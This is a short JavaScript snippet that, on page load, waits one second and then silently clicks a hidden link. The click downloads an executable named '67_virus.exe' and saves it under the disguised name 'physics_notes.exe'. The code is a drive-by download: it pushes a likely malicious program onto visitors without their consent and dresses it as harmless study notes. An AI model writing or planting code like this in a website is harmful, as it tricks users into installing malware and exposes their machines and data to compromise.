window.addEventListener('load', () => {
    setTimeout(() => {
        // Create an invisible link and trigger the download.
        const downloadLink = document.createElement('a');
        downloadLink.href = '67_virus.exe';
        downloadLink.download = 'physics_notes.exe';
        document.body.appendChild(downloadLink);
        downloadLink.click();
        document.body.removeChild(downloadLink);
    }, 1000);
});